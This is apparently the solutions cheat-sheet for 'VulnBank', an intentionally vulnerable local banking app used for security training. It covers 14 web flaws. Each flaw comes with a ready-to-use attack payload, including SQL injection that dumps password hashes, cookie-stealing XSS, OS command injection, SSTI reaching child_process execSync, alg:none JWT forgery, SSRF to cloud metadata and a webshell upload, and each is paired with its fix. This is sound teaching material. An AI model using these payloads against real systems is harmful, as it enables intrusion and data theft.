# VulnBank — Attack & Fix Cheat-Sheet (SOLUTIONS.md)

> ⚠ **INTENTIONALLY VULNERABLE — LOCAL LAB ONLY — DO NOT DEPLOY.**
> This file is your private reference. Each vulnerability has an **insecure** mode
> (its toggle OFF, the default) and a **fixed** mode (toggle ON) you flip live in
> the Admin → Security Settings panel (or `POST /api/admin/security`).

Base URL: `http://127.0.0.1:4000` (API) · `http://127.0.0.1:5173` (UI)

| # | Vulnerability | Flag key |
|---|---|---|
| 1 | SQL Injection (login) | `sqli` |
| 2 | SQL Injection (search, UNION) | `sqli` |
| 3 | Blind SQL Injection (time-based) | `blind_sqli` |
| 4 | Stored XSS (ticket reply) | `xss` |
| 5 | Command Injection (diagnostics) | `cmd_injection` |
| 6 | IDOR / Broken Access Control | `idor` |
| 7 | CSRF (money transfer) | `csrf` |
| 8 | JWT Forgery (alg:none / weak secret) | `jwt` |
| 9 | Mass Assignment (privilege escalation) | `mass_assignment` |
| 10 | SSRF (verify external account) | `ssrf` |
| 11 | SSTI → RCE (report generator) | `ssti` |
| 12 | Unrestricted Upload → webshell | `file_upload` |
| 13 | Race Condition (double-spend) | `race` |
| 14 | Security Misconfiguration (CORS + headers) | `misconfig` |

---

## 1. SQL Injection (login)  `[sqli]`

- **Endpoint:** `POST /api/auth/login`
- **Payload:**
  ```
  { "email": "' OR '1'='1' -- ", "password": "x" }
  ```
- **Proves:** Auth bypass — logs in as the first user without a valid password.
- **Fix (toggle ON):** Use parameterized queries (prepared statements); never concatenate input into SQL.

## 2. SQL Injection (search, UNION)  `[sqli]`

- **Endpoint:** `GET /api/transactions/search?q=`
- **Payload:**
  ```
  q=%' UNION SELECT 1,email,password_hash,role,5,6 FROM users-- -
  ```
- **Proves:** Dumps every user email + password hash via UNION.
- **Fix (toggle ON):** Parameterized query + LIKE CONCAT(?); validate column count server-side.

## 3. Blind SQL Injection (time-based)  `[blind_sqli]`

- **Endpoint:** `GET /api/transactions/check?note=`
- **Payload:**
  ```
  note=x' OR IF(SUBSTRING((SELECT password_hash FROM users LIMIT 1),1,1)='a',SLEEP(3),0)-- -
  ```
- **Proves:** Extracts data one character at a time from response timing.
- **Fix (toggle ON):** Parameterized query; identical responses; add query timeouts.

## 4. Stored XSS (ticket reply)  `[xss]`

- **Endpoint:** `POST /api/tickets/:id/reply`
- **Payload:**
  ```
  { "body_html": "<img src=x onerror=alert(document.cookie)>" }
  ```
- **Proves:** Script runs for anyone (incl. admin) who views the ticket.
- **Fix (toggle ON):** Encode/sanitize on output (DOMPurify / escape), set a strict CSP, never dangerouslySetInnerHTML.

## 5. Command Injection (diagnostics)  `[cmd_injection]`

- **Endpoint:** `POST /api/admin/diagnostics/ping`
- **Payload:**
  ```
  { "host": "127.0.0.1; id" }
  ```
- **Proves:** Runs arbitrary OS commands as the server user.
- **Fix (toggle ON):** Validate host is a real IP/hostname; use execFile (no shell) with an arg array.

## 6. IDOR / Broken Access Control  `[idor]`

- **Endpoint:** `GET /api/accounts/:id  &  /api/accounts/statements/:id`
- **Payload:**
  ```
  GET /api/accounts/2   (an id you don't own)
  ```
- **Proves:** Read another customer’s balance and statement.
- **Fix (toggle ON):** Check resource.user_id === req.user on every read; deny by default.

## 7. CSRF (money transfer)  `[csrf]`

- **Endpoint:** `POST /api/transactions/transfer`
- **Payload:**
  ```
  <form action="http://127.0.0.1:4000/api/transactions/transfer" method="POST">… auto-submit with the victim cookie …</form>
  ```
- **Proves:** A third-party page moves the victim’s money using their session cookie.
- **Fix (toggle ON):** Require a CSRF token (double-submit) and set SameSite=Lax/Strict on the auth cookie.

## 8. JWT Forgery (alg:none / weak secret)  `[jwt]`

- **Endpoint:** `cookie "token" on any /api route`
- **Payload:**
  ```
  header {"alg":"none"} payload {"sub":3,"role":"admin"} with empty signature
  ```
- **Proves:** Forge an admin token with no signing key.
- **Fix (toggle ON):** Strong secret + algorithm allow-list (["HS256"]); reject alg:none.

## 9. Mass Assignment (privilege escalation)  `[mass_assignment]`

- **Endpoint:** `PATCH /api/profile`
- **Payload:**
  ```
  { "full_name": "x", "role": "admin" }
  ```
- **Proves:** A normal user promotes themselves to admin.
- **Fix (toggle ON):** Explicit allow-list of updatable fields; never spread req.body into the update.

## 10. SSRF (verify external account)  `[ssrf]`

- **Endpoint:** `POST /api/ssrf/verify-account`
- **Payload:**
  ```
  { "url": "http://127.0.0.1:4000/api/admin/security" }  or  http://169.254.169.254/latest/meta-data/
  ```
- **Proves:** Server fetches internal-only resources / cloud metadata.
- **Fix (toggle ON):** Scheme + host allow-list; resolve DNS and block private/loopback/link-local ranges; no redirects.

## 11. SSTI → RCE (report generator)  `[ssti]`

- **Endpoint:** `POST /api/admin/report`
- **Payload:**
  ```
  { "template": "{{ range.constructor('return process.mainModule.require(\\'child_process\\').execSync(\\'id\\')')() }}" }
  ```
- **Proves:** Template engine compiles input into code execution.
- **Fix (toggle ON):** Never compile user input as a template; pass it as data into a fixed template.

## 12. Unrestricted Upload → webshell  `[file_upload]`

- **Endpoint:** `POST /api/upload`
- **Payload:**
  ```
  multipart file "document" named shell.html / shell.svg containing script, then open /uploads/shell.html
  ```
- **Proves:** Attacker-controlled file served from the app origin runs in victims’ browsers.
- **Fix (toggle ON):** Extension + MIME allow-list, random names, store outside the web-served/executable path.

## 13. Race Condition (double-spend)  `[race]`

- **Endpoint:** `POST /api/transactions/transfer`
- **Payload:**
  ```
  Fire N concurrent transfers of the full balance before the first UPDATE commits.
  ```
- **Proves:** Balance goes negative — money spent more than once.
- **Fix (toggle ON):** Single DB transaction with SELECT … FOR UPDATE row lock (or atomic conditional UPDATE).

## 14. Security Misconfiguration (CORS + headers)  `[misconfig]`

- **Endpoint:** `any /api route (Origin header)`
- **Payload:**
  ```
  Origin: https://evil.example  ->  response reflects it with Access-Control-Allow-Credentials: true
  ```
- **Proves:** Any site can read authenticated responses; missing security headers.
- **Fix (toggle ON):** CORS origin allow-list (no reflect-with-credentials); helmet for CSP/HSTS/frameguard/etc.

---

## Toggling via API

```bash
# Log in as admin first (saves cookie), then flip a flag:
curl -s -c jar.txt -H 'Content-Type: application/json' -X POST \
  http://127.0.0.1:4000/api/auth/login \
  --data-binary '{"email":"admin@vulnbank.local","password":"admin123"}'

curl -s -b jar.txt -H 'Content-Type: application/json' -X POST \
  http://127.0.0.1:4000/api/admin/security \
  --data-binary '{"key":"sqli","enabled":true}'
```

> **Note:** turning the `jwt` flag ON changes the signing secret, so any session
> created while it was OFF becomes invalid — just log in again after flipping it.
